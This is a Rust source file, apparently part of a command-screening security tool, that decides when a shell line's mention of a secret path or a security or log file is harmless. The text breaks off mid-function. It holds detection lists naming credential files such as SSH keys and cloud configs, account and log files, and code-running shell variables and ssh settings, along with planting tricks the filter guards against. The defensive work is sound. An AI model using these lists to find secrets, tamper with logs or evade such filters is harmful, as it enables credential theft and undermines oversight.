//! What a line does to the object a finding names: the effect gate.
//!
//! A secret read and a security tool, an account file or a log tampered
//! with are found by a word: a key's path, `chpasswd`, `/var/log`. The same
//! word stands in work that does nothing to it: a search pattern (`grep -n
//! chpasswd report.txt`), a listing (`ls -l ~/.ssh`), the key the ssh
//! client signs with (`ssh -i ~/.ssh/id_ed25519 host`), a log read (`tail
//! /var/log/apt/history.log`). This reading places every word that holds
//! the object by what its program does with it, from a table of programs
//! and their options (in the spirit of PaSh's command annotations), and a
//! finding goes only where every place is one its family allows:
//!
//! - a secret: shown as text or looked at (its name, mode, existence),
//!   never read;
//! - a security tool, an account file or a log: shown, looked at or read,
//!   never written, run, stopped or sent.
//!
//! Anything the table does not read places the object as [`Effect::Other`],
//! and `Other` keeps the finding: a program or an option it does not know,
//! a program that is not the system's of its name (`./grep`, `~/bin/rg`),
//! anything outside the small grammar the gate understands whole
//! ([`understood`]: no substitution, operator expansion, variable the
//! shell reads by itself, loop, function or program outside the table),
//! a word the shell expands, output piped into a program that is not a
//! known reader of text, a file written that a later command names or an
//! agent loads, a function, a group or a loop piped. A finding goes only
//! when the line judged again with the object's words neutral no longer
//! raises it and raises nothing else that it did not
//! ([`findings_let_go`]): a word of the family that shares the line with
//! the real trigger frees nothing. No model decides; the table and the
//! parse do.

use crate::mcp::CommandAnalysis;
use crate::shell_words::{read_line, Command, Line, Mark, Word};

/// What a command does with a word that holds the object.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum Effect {
    /// Printed, or matched against as a search pattern.
    Text,
    /// Its name, mode or existence looked at, or (a key handed to the ssh
    /// client) used to sign without being shown.
    Inspect,
    /// Its contents read, and what is printed kept on this host as text.
    Read,
    /// Written, run, sent, stopped, handed to a program or an option the
    /// table does not know, or a word the shell expands.
    Other,
}

use Effect::{Inspect, Other, Read, Text};

/// The families of findings the gate reads.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Family {
    /// A credential: a key, a token, a secrets file.
    Secret,
    /// A security tool, an account file or a log.
    Tamper,
}

/// The family of a finding, by its signal. Every other signal is out of
/// this reading and keeps its charge.
fn family(signal: &str) -> Option<Family> {
    match signal {
        "sensitive_credential_read"
        | "protected_secret_read"
        | "credential_read_outside_project"
        | "credential_exposure"
        | "kubernetes_secret_read" => Some(Family::Secret),
        "security_tooling_tamper" => Some(Family::Tamper),
        _ => None,
    }
}

/// The words of a family a line may name, lowercase.
const SECRET_OBJECTS: &[&str] = &[
    ".ssh",
    "id_rsa",
    "id_ed25519",
    "id_ecdsa",
    ".pem",
    ".key",
    ".env",
    ".netrc",
    ".pgpass",
    ".aws",
    ".kube",
    ".docker/config",
    ".npmrc",
    ".pypirc",
    ".vault-token",
    ".git-credentials",
    "credentials",
    "token",
    "secret",
    ".gnupg",
    "shadow",
];

const TAMPER_OBJECTS: &[&str] = &[
    "sudoers",
    "/etc/passwd",
    "/etc/shadow",
    "/etc/group",
    "chpasswd",
    "passwd",
    "usermod",
    "gpasswd",
    "useradd",
    "_history",
    "/var/log",
    "wtmp",
    "lastlog",
    "auth.log",
    "syslog",
    "journal",
    "auditd",
    "auditctl",
    "apparmor",
    "setenforce",
    "ulimit",
];

fn objects(family: Family) -> &'static [&'static str] {
    match family {
        Family::Secret => SECRET_OBJECTS,
        Family::Tamper => TAMPER_OBJECTS,
    }
}

/// What a family lets its object be and still let the finding go: a
/// secret only shown or looked at; a tool, an account file or a log read
/// too (reading one changes none of them).
fn allowed(family: Family, effect: Effect) -> bool {
    match family {
        Family::Secret => matches!(effect, Text | Inspect),
        Family::Tamper => effect != Other,
    }
}

/// Programs whose every word is printed or ignored.
const TEXT_PROGRAMS: &[&str] = &["echo", "printf", "true", "false", ":"];

/// Programs that only look at the names, modes or existence of their words.
const INSPECT_PROGRAMS: &[&str] = &[
    "ls", "stat", "test", "[", "[[", "realpath", "readlink", "dirname", "basename", "which", "type",
];

/// Programs that read their files and print what they read, and write none.
const READ_PROGRAMS: &[&str] = &["cat", "head", "tail", "wc", "nl", "tac", "cut"];

/// Searches: a pattern, then files read.
const SEARCH_PROGRAMS: &[&str] = &["grep", "egrep", "fgrep", "rg"];

/// Programs that only read the text piped into them and print it: none
/// runs it, and none writes a file but through the line's redirections.
const READERS: &[&str] = &[
    "cat", "grep", "egrep", "fgrep", "rg", "head", "tail", "wc", "cut", "tr", "nl",
];

/// Programs that run code they are handed: a file the line wrote may be it.
const RUNNERS: &[&str] = &[
    "sh", "bash", "zsh", "dash", "ksh", "fish", "csh", "tcsh", "eval", "source", ".", "python",
    "python3", "node", "perl", "ruby", "php", "lua", "xargs", "awk", "gawk",
];

/// Longest line the gate reads: a longer one keeps every finding.
const LONGEST_LINE: usize = 16_384;

/// The options of a search program.
struct Search {
    /// Short options that take a value.
    valued: &'static str,
    /// Short options that take none.
    flags: &'static str,
    /// Long options that take none.
    long_flags: &'static [&'static str],
    /// Long options whose value, written after `=`, is a glob, a count or
    /// a setting.
    long_text: &'static [&'static str],
}

const GREP_LONG_FLAGS: &[&str] = &[
    "count",
    "files-with-matches",
    "files-without-match",
    "ignore-case",
    "no-ignore-case",
    "invert-match",
    "line-number",
    "recursive",
    "dereference-recursive",
    "word-regexp",
    "line-regexp",
    "no-filename",
    "with-filename",
    "only-matching",
    "quiet",
    "silent",
    "extended-regexp",
    "fixed-strings",
    "basic-regexp",
    "perl-regexp",
    "null",
    "null-data",
    "text",
    "no-messages",
    "byte-offset",
    "initial-tab",
    "line-buffered",
    "color",
    "colour",
];

const GREP_LONG_TEXT: &[&str] = &[
    "include",
    "exclude",
    "exclude-dir",
    "color",
    "colour",
    "label",
    "binary-files",
    "max-count",
    "context",
    "after-context",
    "before-context",
];

const GREP: Search = Search {
    valued: "ABCDdefm",
    flags: "EFGHILPRTUVZabchilnoqrsuvwxyz0123456789",
    long_flags: GREP_LONG_FLAGS,
    long_text: GREP_LONG_TEXT,
};

const RG: Search = Search {
    valued: "ABCEMTdefgjmrt",
    flags: "0FHILNPSUVabchilnopqsuvwxz",
    long_flags: &[
        "count",
        "files-with-matches",
        "files-without-match",
        "ignore-case",
        "smart-case",
        "case-sensitive",
        "invert-match",
        "line-number",
        "no-line-number",
        "word-regexp",
        "line-regexp",
        "no-filename",
        "with-filename",
        "only-matching",
        "quiet",
        "fixed-strings",
        "hidden",
        "no-ignore",
        "follow",
        "heading",
        "no-heading",
        "vimgrep",
        "column",
        "trim",
        "text",
        "null",
        "no-messages",
        "no-config",
    ],
    long_text: &[
        "glob",
        "iglob",
        "type",
        "type-not",
        "max-count",
        "max-depth",
        "context",
        "after-context",
        "before-context",
        "color",
        "colors",
        "sort",
        "sortr",
    ],
};

const GIT_GREP: Search = Search {
    valued: "ABCefm",
    flags: "EFGHILPWachilnoqvwz0123456789",
    long_flags: &[
        "count",
        "files-with-matches",
        "files-without-match",
        "ignore-case",
        "invert-match",
        "line-number",
        "word-regexp",
        "no-filename",
        "only-matching",
        "quiet",
        "extended-regexp",
        "fixed-strings",
        "basic-regexp",
        "perl-regexp",
        "cached",
        "untracked",
        "no-index",
        "full-name",
        "show-function",
        "function-context",
        "break",
        "heading",
        "null",
        "text",
        "column",
    ],
    long_text: &[
        "max-depth",
        "max-count",
        "context",
        "after-context",
        "before-context",
        "color",
    ],
};

/// The ssh client's short options that take a value.
const SSH_VALUED: &str = "BbcDEeFIiJLlmOoPpQRSWw";

/// The ssh client's short options that take none and do nothing with a
/// file or a command here (`-A`, which forwards the agent, is not one).
const SSH_FLAGS: &str = "46CGKMNTVXYafgknqstvxy";

/// `-o` settings of the ssh client that name no file and run nothing.
const SSH_TEXT_SETTINGS: &[&str] = &[
    "batchmode",
    "connecttimeout",
    "connectionattempts",
    "stricthostkeychecking",
    "serveraliveinterval",
    "serveralivecountmax",
    "port",
    "user",
    "hostname",
    "loglevel",
    "requesttty",
    "identitiesonly",
    "passwordauthentication",
    "pubkeyauthentication",
    "kbdinteractiveauthentication",
    "preferredauthentications",
    "compression",
    "exitonforwardfailure",
    "tcpkeepalive",
    "addressfamily",
    "checkhostip",
    "numberofpasswordprompts",
];

/// `-o` settings that name a key the client signs with.
const SSH_KEY_SETTINGS: &[&str] = &["identityfile", "certificatefile"];

/// Every place a word holding `object` (lowercase) stands in `text`, with
/// its effect.
pub(crate) fn places_of(text: &str, object: &str) -> Vec<Effect> {
    let mut found = Vec::new();
    places_in(text, object, 0, &mut found);
    found
}

fn places_in(text: &str, object: &str, depth: u8, found: &mut Vec<Effect>) {
    if depth > 3 {
        found.push(Other);
        return;
    }
    let line = read_line(text);
    let contained = contained(text, &line) && understood(text);
    let runs = runs_code(&line);
    for command in &line.commands {
        command_places(command, object, contained, runs, depth, found);
    }
    // A substitution's output is handed to the command around it, and an
    // array's words may be run by a later command.
    if line
        .nested
        .iter()
        .chain(&line.arrays)
        .any(|inner| inner.to_ascii_lowercase().contains(object))
    {
        found.push(Other);
    }
}

/// Whether what the line prints stays on this host as text: it defines no
/// function, every pipe feeds a program that only reads and prints
/// ([`READERS`]), and every file it writes is a note no later command names
/// (or `/dev/null`). A group or a loop piped (`( ... ) | sh`, `done | sh`)
/// is no command the pipe ends, so any pipe after a `)` or a `}` counts as
/// one into a program not known.
fn contained(text: &str, line: &Line) -> bool {
    if text.contains("()") || text.contains("function ") || group_piped(text) {
        return false;
    }
    line.commands.iter().enumerate().all(|(at, command)| {
        let rest = &line.commands[at + 1..];
        (!command.piped || rest.first().is_some_and(is_reader))
            && command
                .writes
                .iter()
                .all(|target| stored_only(target, rest))
    })
}

/// Whether a pipe (`|` or `|&`, not `||`) follows a `)` or a `}`, blanks
/// aside.
pub(super) fn group_piped(text: &str) -> bool {
    let chars: Vec<char> = text.chars().collect();
    chars.iter().enumerate().any(|(at, c)| {
        *c == '|'
            && chars.get(at + 1) != Some(&'|')
            && chars[..at]
                .iter()
                .rev()
                .find(|c| !c.is_whitespace())
                .is_some_and(|c| matches!(c, ')' | '}'))
    })
}

/// The program a command runs, lowercase and without its folder, past
/// the wrappers that only run it (`sudo`, `timeout`, `env`). A launcher
/// that builds the command from its input (`xargs`, `npx`) is the program:
/// what it is handed becomes words of a command, not text. `None` where
/// the program is not the system's of its name ([`system_command`]): a
/// file of the work named `grep` does whatever it was written to do.
fn program_of(command: &Command) -> Option<(usize, String)> {
    let texts: Vec<String> = command.words.iter().map(|w| w.text.clone()).collect();
    let at = super::effective_command_index(&texts)?;
    system_command(&command.words, at).then(|| (at, super::program_name(&texts[at])))
}

/// Whether a word is handed to its program as written: plain, or the
/// `[`, `[[`, `]` and `]]` of a test, which the reader marks as the start
/// or end of a bracket expression.
fn literal(word: &Word) -> bool {
    word.is_plain() || matches!(word.text.as_str(), "[" | "[[" | "]" | "]]")
}

/// Whether the program at `at` of a command's words is the system's
/// program of its name: written plainly as a bare name, found through the
/// search path, or in `/bin` or `/usr/bin`, after words that hold no
/// folder and set nothing in its environment (`NAME=value`, `env
/// NAME=value`). A program run from the work tree or the home (`./grep`,
/// `bin/rg`, `~/bin/grep`) may be a file the session wrote.
pub(super) fn system_command(words: &[Word], at: usize) -> bool {
    let Some(program) = words.get(at) else {
        return false;
    };
    let in_system = match program.text.rsplit_once('/') {
        None => true,
        Some((folder, name)) => matches!(folder, "/bin" | "/usr/bin") && !name.is_empty(),
    };
    literal(program)
        && in_system
        && words[..at].iter().all(|word| {
            // A folder handed to a wrapper may be where it looks the
            // program up (`env -P .`).
            word.is_plain()
                && !word.text.contains(['/', '='])
                && !word.text.starts_with('~')
                && !matches!(word.text.as_str(), "." | "..")
        })
}

/// `git` commands that only read the repository; every other one may
/// write a tree (`clone`, `checkout`, `pull`, `apply`, `worktree`).
const GIT_READS: &[&str] = &[
    "grep",
    "log",
    "show",
    "diff",
    "status",
    "ls-files",
    "ls-tree",
    "blame",
    "rev-parse",
    "describe",
    "cat-file",
    "shortlog",
    "reflog",
    "rev-list",
    "merge-base",
    "var",
    "help",
    "version",
];

/// The `git` command of `args` (the words after `git`), past its own
/// options (`-C dir`, `-c name=value`).
fn git_command(args: &[Word]) -> Option<&str> {
    let mut words = args.iter().map(|word| word.text.as_str());
    while let Some(word) = words.next() {
        match word {
            "-C" | "-c" | "--git-dir" | "--work-tree" | "--namespace" => {
                words.next();
            }
            option if option.starts_with('-') => {}
            command => return Some(command),
        }
    }
    None
}

/// Whether the line may put a program on the search path under a name it
/// runs bare: a word, an operand or a file written (`> ~/.local/bin/grep`,
/// `cp ./x /usr/local/bin/grep`, `tee ~/bin/grep`) whose last part is the
/// name of a program the line runs bare, or a copy or a write through
/// `tee` whose names it does not show (a folder copied whole, a word the
/// shell expands). Every other program that puts files is outside the
/// grammar ([`understood`]).
fn plants_a_program(commands: &[Command]) -> bool {
    let mut bare = Vec::new();
    let mut placed = Vec::new();
    for command in commands {
        let texts: Vec<String> = command.words.iter().map(|w| w.text.clone()).collect();
        let at = super::effective_command_index(&texts);
        let program = at.map(|at| super::program_name(&texts[at]));
        // A word places a file under its last part where it is a path, or
        // an operand of a program that copies, links, moves or writes
        // files (`cp grep ~/.local/bin/`).
        let mover = program
            .as_deref()
            .is_some_and(|program| matches!(program, "cp" | "tee" | "scp"));
        for (index, word) in command.words.iter().enumerate() {
            let name = word
                .text
                .rsplit('/')
                .next()
                .unwrap_or_default()
                .to_ascii_lowercase();
            if at.is_some_and(|at| index <= at) && !word.text.contains('/') {
                bare.push(name);
            } else if word.text.contains('/') || mover {
                placed.push(name);
            }
        }
        placed.extend(command.writes.iter().map(|word| {
            word.text
                .rsplit('/')
                .next()
                .unwrap_or_default()
                .to_ascii_lowercase()
        }));
        let (Some(at), Some(program)) = (at, program) else {
            continue;
        };
        let args = &command.words[at + 1..];
        let expanded = || args.iter().any(|word| !word.is_plain());
        // A folder copied whole: not where every source is a secrets file
        // (`cp -a ../main/.env ./`).
        let whole_folders = || {
            let sources: Vec<&Word> = args
                .iter()
                .filter(|word| !word.text.starts_with('-'))
                .collect();
            args.iter().any(|word| {
                word.text == "--recursive"
                    || word.text == "--archive"
                    || (word.text.starts_with('-')
                        && !word.text.starts_with("--")
                        && word.text.contains(['r', 'R', 'a']))
            }) && !(sources.len() >= 2
                && sources[..sources.len() - 1]
                    .iter()
                    .all(|word| super::check_sensitive_path(&word.text).is_some()))
        };
        if (program == "cp" && (expanded() || whole_folders())) || (program == "tee" && expanded())
        {
            return true;
        }
    }
    bare.iter()
        .any(|name| !name.is_empty() && placed.contains(name))
}

/// `ssh` settings that run, load or include something here: a command, a
/// library, a file of settings.
const SSH_LOCAL_SETTINGS: &[&str] = &[
    "proxycommand",
    "localcommand",
    "permitlocalcommand",
    "knownhostscommand",
    "pkcs11provider",
    "securitykeyprovider",
    "include",
];

/// Whether an ssh client (`ssh`, `scp` that uploads) runs nothing here and
/// writes nothing here: no configuration file (`-F`), log file (`-E`),
/// setting of [`SSH_LOCAL_SETTINGS`], and for `scp` a destination on the
/// other host and no folder copied whole.
pub(super) fn ssh_client_inert(program: &str, args: &[String]) -> bool {
    let mut words = args.iter().map(String::as_str).peekable();
    let mut operands = Vec::new();
    while let Some(word) = words.next() {
        if word == "--" {
            operands.extend(words.by_ref());
            break;
        }
        if let Some(glued) = word.strip_prefix("-o") {
            let setting = if glued.is_empty() {
                words.next().unwrap_or_default()
            } else {
                glued
            }
            .to_ascii_lowercase();
            if SSH_LOCAL_SETTINGS
                .iter()
                .any(|name| setting.starts_with(name))
            {
                return false;
            }
        } else if let Some(letters) = word.strip_prefix('-') {
            if letters.contains(['F', 'E', 'r', 'R', 'o']) || letters.starts_with('-') {
                return false;
            }
            if letters.ends_with([
                'i', 'p', 'P', 'l', 'J', 'c', 'S', 'b', 'D', 'L', 'W', 'Q', 'm', 'O', 'w', 'e',
            ]) {
                words.next();
            }
        } else {
            operands.push(word);
        }
    }
    program != "scp"
        || operands.last().is_some_and(|destination| {
            destination
                .split('/')
                .next()
                .is_some_and(|host| host.contains(':'))
        })
}

/// The programs the gate and the `.env` rule understand whole, each read
/// from a table here: printed or looked at, read and printed, searched,
/// the place and the shell's own settings, folders and modes, a copy, a
/// write through `tee`, the ssh client, a shell reading a here-document.
const UNDERSTOOD_PROGRAMS: &[&str] = &[
    "echo", "printf", "true", "false", ":", "ls", "stat", "test", "[", "[[", "realpath",
    "readlink", "dirname", "basename", "which", "type", "cat", "head", "tail", "wc", "nl", "tac",
    "cut", "tr", "grep", "egrep", "fgrep", "rg", "git", "cd", "pushd", "popd", "pwd", "set",
    "umask", "mkdir", "chmod", "chown", "chgrp", "sleep", "id", "whoami", "date", "uname",
    "hostname", "cp", "tee", "ssh", "autossh", "scp", "bash", "sh", "dash", "zsh", "ksh",
];

/// The wrappers understood in front of a program: they run it as it is.
const UNDERSTOOD_WRAPPERS: &[&str] = &["sudo", "timeout", "nice", "command", "env"];

/// The words of a compound command understood: a branch and a group.
const UNDERSTOOD_KEYWORDS: &[&str] = &["if", "then", "else", "elif", "fi", "!", "{", "}", "]]"];

/// Variables the shell reads by itself, wherever the line sets them: the
/// prompts and the trace prefix (whose substitutions run), the files every
/// shell runs first, word splitting, the search path, the shell's own
/// options and the patterns it ignores, the trace's output, option order,
/// and a file of options (`RIPGREP_CONFIG_PATH`: an `rg --pre` there runs a
/// program on every file searched). A name ending in `_OPTIONS` (such as
/// `GREP_OPTIONS`) and the dynamic loader's (`LD_*`, `DYLD_*`) are matched
/// by their ends.
const EVALUATED_VARIABLES: &[&str] = &[
    "PS0",
    "PS1",
    "PS2",
    "PS3",
    "PS4",
    "PROMPT_COMMAND",
    "BASH_ENV",
    "ENV",
    "IFS",
    "PATH",
    "SHELLOPTS",
    "BASHOPTS",
    "GLOBIGNORE",
    "BASH_XTRACEFD",
    "POSIXLY_CORRECT",
    "RIPGREP_CONFIG_PATH",
];

/// The `set -o` settings understood: they change when a line stops or
/// what it prints, never what a word is.
const UNDERSTOOD_SETTINGS: &[&str] = &["errexit", "nounset", "pipefail", "xtrace", "verbose"];

/// Whether the effect gate and the `.env` rule understand `text` whole:
/// the line holds nothing but the small grammar both read completely,
/// and anything else keeps every finding as main charges it.
///
/// - Programs: the [`UNDERSTOOD_PROGRAMS`], the system's of their names
///   ([`system_command`]) and not put in place by the line
///   ([`plants_a_program`]), behind an
///   [`UNDERSTOOD_WRAPPERS`] at most (`env` with no option), `git` only
///   to read, `set` only with `-e`, `-u`, `-x`, `-v` and the
///   [`UNDERSTOOD_SETTINGS`], `printf` without `-v`, the ssh client as
///   [`ssh_client_inert`] reads it, a shell only reading a here-document
///   that is itself understood.
/// - Words: literal, single-quoted, double-quoted, and `$NAME` or
///   `${NAME}` of a name the line sets once, to a literal, before it uses
///   it. No other expansion: no substitution (`$(...)`, `` `...` ``,
///   `<(...)`, `>(...)`), arithmetic (`$((...))`, `((...))`, `$[...]`),
///   operator in `${...}`, ANSI-C or locale quoting (`$'...'`, `$"..."`),
///   here-string, special parameter, array, or pattern the word starts
///   with.
/// - No variable of [`EVALUATED_VARIABLES`] (nor one ending in
///   `_OPTIONS`, nor the dynamic loader's) anywhere on the line.
/// - Separators: `;`, `&&`, `||`, a line break, a pipe and the
///   redirections; the words of [`UNDERSTOOD_KEYWORDS`]. No background
///   `&`, `|&`, parenthesis, loop, `case`, function, `coproc`.
pub(super) fn understood(text: &str) -> bool {
    understood_at(text, 0)
}

fn understood_at(text: &str, depth: u8) -> bool {
    if depth > 2 || text.len() > LONGEST_LINE {
        return false;
    }
    let evaluated = text
        .split(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
        .any(|word| {
            EVALUATED_VARIABLES.contains(&word)
                || (word.len() > "_OPTIONS".len() && word.ends_with("_OPTIONS"))
                || ["LD_", "DYLD_"]
                    .iter()
                    .any(|prefix| word.len() > prefix.len() && word.starts_with(prefix))
        });
    if evaluated || !syntax_understood(text) {
        return false;
    }
    let line = read_line(text);
    // The reader keeps the inside of every `${...}` as a line of its own:
    // here only a name, which [`syntax_understood`] already holds to.
    let a_name = |inner: &String| {
        !inner.is_empty() && inner.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    };
    line.nested.iter().all(a_name)
        && line.arrays.is_empty()
        && expansions_understood(text, &line)
        && !plants_a_program(&line.commands)
        && line
            .commands
            .iter()
            .all(|command| command_understood(command, depth))
}

/// Whether the shell syntax of `text` is in the grammar: no expansion form
/// but `$NAME` and `${NAME}`, no parenthesis outside quotes, no background
/// `&`, no `|&`. Here-documents whose delimiter is quoted are data and are
/// not read.
fn syntax_understood(text: &str) -> bool {
    let Some(view) = shell_view(text) else {
        return false;
    };
    const FORMS: &[&str] = &["$(", "`", "<(", ">(", "((", "$[", "<<<"];
    if FORMS.iter().any(|form| view.contains(form)) {
        return false;
    }
    let chars: Vec<char> = view.chars().collect();
    for (at, c) in chars.iter().enumerate() {
        if *c != '$' {
            continue;
        }
        let rest = &chars[at + 1..];
        let name_at = usize::from(rest.first() == Some(&'{'));
        let name: String = rest[name_at..]
            .iter()
            .take_while(|c| c.is_ascii_alphanumeric() || **c == '_')
            .collect();
        let starts = name
            .chars()
            .next()
            .is_some_and(|c| c.is_ascii_alphabetic() || c == '_');
        let closed = name_at == 0 || rest.get(name_at + name.len()) == Some(&'}');
        if !starts || name == "_" || !closed {
            return false;
        }
    }
    true
}

/// `text` as the shell expands it: single-quoted text, escaped characters
/// and the bodies of here-documents whose delimiter is quoted turned to
/// blanks (none of it expands), the rest as written. `None` for what the
/// grammar does not hold: a parenthesis, a background `&` or a `|&`
/// outside quotes, ANSI-C or locale quoting (`$'...'`, `$"..."`), a quote
/// left open.
fn shell_view(text: &str) -> Option<String> {
    let body = super::strip_inert_heredoc_bodies(text);
    let chars: Vec<char> = body.chars().collect();
    let mut view = String::with_capacity(body.len());
    let (mut single, mut double) = (false, false);
    let mut at = 0;
    while let Some(&c) = chars.get(at) {
        let next = chars.get(at + 1).copied();
        if single {
            single = c != '\'';
            view.push(' ');
        } else if double {
            match c {
                '\\' if matches!(next, Some('$' | '`' | '"' | '\\' | '\n')) => {
                    view.push_str("  ");
                    at += 1;
                }
                '"' => {
                    double = false;
                    view.push(' ');
                }
                _ => view.push(c),
            }
        } else {
            match c {
                '\\' => {
                    view.push_str("  ");
                    at += 1;
                }
                '\'' => {
                    single = true;
                    view.push(' ');
                }
                '"' => {
                    double = true;
                    view.push(' ');
                }
                '$' if matches!(next, Some('\'' | '"')) => return None,
                '(' | ')' => return None,
                '&' => {
                    let before = at.checked_sub(1).map(|i| chars[i]);
                    let joined = next == Some('&')
                        || before == Some('&')
                        || matches!(before, Some('>' | '<'))
                        || next == Some('>');
                    if !joined || before == Some('|') {
                        return None;
                    }
                    view.push(c);
                }
                _ => view.push(c),
            }
        }
        at += 1;
    }
    (!single && !double).then_some(view)
}

/// Whether every `$NAME` and `${NAME}` of `text` names a variable the line
/// sets once, to a literal (no expansion, pattern or blank, not an
/// option), before it uses it.
fn expansions_understood(text: &str, line: &Line) -> bool {
    let mut set: Vec<(String, &Word)> = Vec::new();
    for command in &line.commands {
        let texts: Vec<String> = command.words.iter().map(|w| w.text.clone()).collect();
        if super::effective_command_index(&texts).is_none() {
            for word in &command.words {
                if let Some((name, _)) = word.text.split_once('=') {
                    set.push((name.to_string(), word));
                }
            }
        }
    }
    let Some(view) = shell_view(text) else {
        return false;
    };
    let mut used: Vec<(String, usize)> = Vec::new();
    for (at, _) in view.match_indices('$') {
        let rest = &view[at + 1..];
        let rest = rest.strip_prefix('{').unwrap_or(rest);
        let name: String = rest
            .chars()
            .take_while(|c| c.is_ascii_alphanumeric() || *c == '_')
            .collect();
        if !used.iter().any(|(seen, _)| *seen == name) {
            used.push((name, at));
        }
    }
    // Where `name=` first stands as a word of its own.
    let assigned_at = |name: &str| {
        let wanted = format!("{name}=");
        view.match_indices(&wanted)
            .find(|(at, _)| {
                view[..*at]
                    .chars()
                    .next_back()
                    .is_none_or(|c| !(c.is_ascii_alphanumeric() || c == '_'))
            })
            .map(|(at, _)| at)
    };
    used.iter().all(|(name, first)| {
        let given: Vec<&&Word> = set
            .iter()
            .filter(|(set_name, _)| set_name == name)
            .map(|(_, word)| word)
            .collect();
        let [word] = given.as_slice() else {
            return false;
        };
        let value = word.text.split_once('=').map_or("", |(_, value)| value);
        let literal = word.is_plain()
            && !value.is_empty()
            && !value.starts_with('-')
            && !value.contains(char::is_whitespace);
        literal && assigned_at(name).is_some_and(|assigned| assigned < *first)
    })
}

/// Whether one command of the line is in the grammar ([`understood`]).
fn command_understood(command: &Command, depth: u8) -> bool {
    let starts_with_a_pattern = command
        .words
        .iter()
        .chain(&command.writes)
        .chain(&command.reads)
        .any(|word| !literal(word) && word.marks.first() == Some(&Mark::Pattern));
    if starts_with_a_pattern {
        return false;
    }
    let texts: Vec<String> = command.words.iter().map(|w| w.text.clone()).collect();
    let start = texts
        .iter()
        .position(|word| !UNDERSTOOD_KEYWORDS.contains(&word.as_str()))
        .unwrap_or(texts.len());
    let rest = &texts[start..];
    let words = &command.words[start..];
    let Some(at) = super::effective_command_index(rest) else {
        // Only assignments, read by [`expansions_understood`].
        return words.iter().all(|word| {
            word.text.split_once('=').is_some_and(|(name, _)| {
                !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
            }) && word.is_plain()
        });
    };
    let program = super::program_name(&rest[at]);
    let args = &rest[at + 1..];
    let wrapped = at == 0
        || (UNDERSTOOD_WRAPPERS.contains(&super::program_name(&rest[0]).as_str())
            && (rest[0] != "env" || at == 1));
    let read = match program.as_str() {
        "git" => git_command(&words[at + 1..]).is_some_and(|git| GIT_READS.contains(&git)),
        "printf" => !args.iter().any(|word| word.starts_with("-v")),
        "set" => set_understood(args),
        // What the client reads on its input goes to the line it runs on
        // the other host, a shell when it names none: it is code there.
        "ssh" | "autossh" | "scp" => {
            ssh_client_inert(&program, args)
                && command
                    .inputs
                    .iter()
                    .all(|input| understood_at(input, depth + 1))
        }
        "bash" | "sh" | "dash" | "zsh" | "ksh" => {
            args.iter()
                .all(|word| word.starts_with('-') && !word.contains('c'))
                && !command.inputs.is_empty()
                && command
                    .inputs
                    .iter()
                    .all(|input| understood_at(input, depth + 1))
        }
        other => UNDERSTOOD_PROGRAMS.contains(&other),
    };
    wrapped && read && system_command(words, at)
}

/// Whether the words of a `set` only turn on or off errexit, nounset,
/// xtrace, verbose or pipefail.
fn set_understood(args: &[String]) -> bool {
    let mut words = args.iter();
    while let Some(word) = words.next() {
        let Some(letters) = word.strip_prefix('-').or_else(|| word.strip_prefix('+')) else {
            return false;
        };
        if letters.is_empty() || letters.starts_with('-') {
            return false;
        }
        for (at, letter) in letters.char_indices() {
            match letter {
                'e' | 'u' | 'x' | 'v' => {}
                'o' if at + 1 == letters.len() => {
                    if !words
                        .next()
                        .is_some_and(|setting| UNDERSTOOD_SETTINGS.contains(&setting.as_str()))
                    {
                        return false;
                    }
                }
                _ => return false,
            }
        }
    }
    true
}

fn is_reader(command: &Command) -> bool {
    program_of(command).is_some_and(|(_, program)| READERS.contains(&program.as_str()))
}

/// Whether a file a command writes only keeps text: `/dev/null`, or a
/// note (`.md`, `.txt`, `.log`, `.csv`, `.out`) that is no agent's
/// instructions and no later command of the line names.
fn stored_only(target: &Word, later: &[Command]) -> bool {
    let path = target.text.to_ascii_lowercase();
    if !target.is_plain() {
        return false;
    }
    if matches!(path.as_str(), "/dev/null" | "/dev/stdout" | "/dev/stderr") {
        return true;
    }
    let name = path.rsplit('/').next().unwrap_or_default();
    let note = [".md", ".txt", ".log", ".csv", ".out"]
        .iter()
        .any(|suffix| name.ends_with(suffix));
    let instructions = [
        "agents.md",
        "claude.md",
        "gemini.md",
        "copilot-instructions.md",
    ]
    .iter()
    .any(|file| name.ends_with(file))
        || [".claude/", ".cursor/", ".codex/", ".gemini/", ".github/"]
            .iter()
            .any(|folder| path.contains(folder));
    let named_later = later
        .iter()
        .flat_map(|c| c.words.iter().chain(&c.writes).chain(&c.reads))
        .any(|word| word.text.to_ascii_lowercase().contains(name));
    note && !instructions && !named_later
}

/// Whether the line runs code it is handed or builds: a shell, `eval`,
/// `source`, an interpreter, `xargs`; a program named by an expansion or
/// a path (a file the line wrote may be it); a substitution.
fn runs_code(line: &Line) -> bool {
    !line.nested.is_empty()
        || line
            .commands
            .iter()
            .any(|command| match program_of(command) {
                Some((at, program)) => {
                    let word = &command.words[at];
                    !word.is_plain()
                        || word.text.contains('/')
                        || RUNNERS.contains(&program.as_str())
                }
                None => !command.words.is_empty(),
            })
}

/// Whether a word holds the object.
fn holds(word: &Word, object: &str) -> bool {
    word.text.to_ascii_lowercase().contains(object)
}

/// The effect of a word placed at `effect`: `Other` where the shell
/// changes it (an expansion, a substitution, quoted text that still holds
/// one, as an arithmetic test reads it) or where the line's output does
/// not stay text ([`contained`]). An assignment in front of the program
/// (`PAGER=`, a value a program may run) is a word before it: `Other`.
fn placed(word: &Word, effect: Effect, contained: bool) -> Effect {
    let expands = word.text.contains('$') || word.text.contains('`') || word.has(Mark::Expansion);
    if expands || !contained {
        Other
    } else {
        effect
    }
}

fn command_places(
    command: &Command,
    object: &str,
    contained: bool,
    runs: bool,
    depth: u8,
    found: &mut Vec<Effect>,
) {
    let program = program_of(command);
    let name = program.as_ref().map_or("", |(_, name)| name.as_str());
    match &program {
        Some((at, name)) if name == "ssh" => {
            // The wrapper's words and the program's own name.
            for word in &command.words[..=*at] {
                if holds(word, object) {
                    found.push(Other);
                }
            }
            ssh_places(&command.words[at + 1..], object, contained, depth, found);
        }
        _ => {
            let mut effects = vec![Other; command.words.len()];
            if let Some((at, name)) = &program {
                effects[at + 1..].copy_from_slice(&arg_effects(name, &command.words[at + 1..]));
            }
            for (word, effect) in command.words.iter().zip(effects) {
                if holds(word, object) {
                    found.push(placed(word, effect, contained));
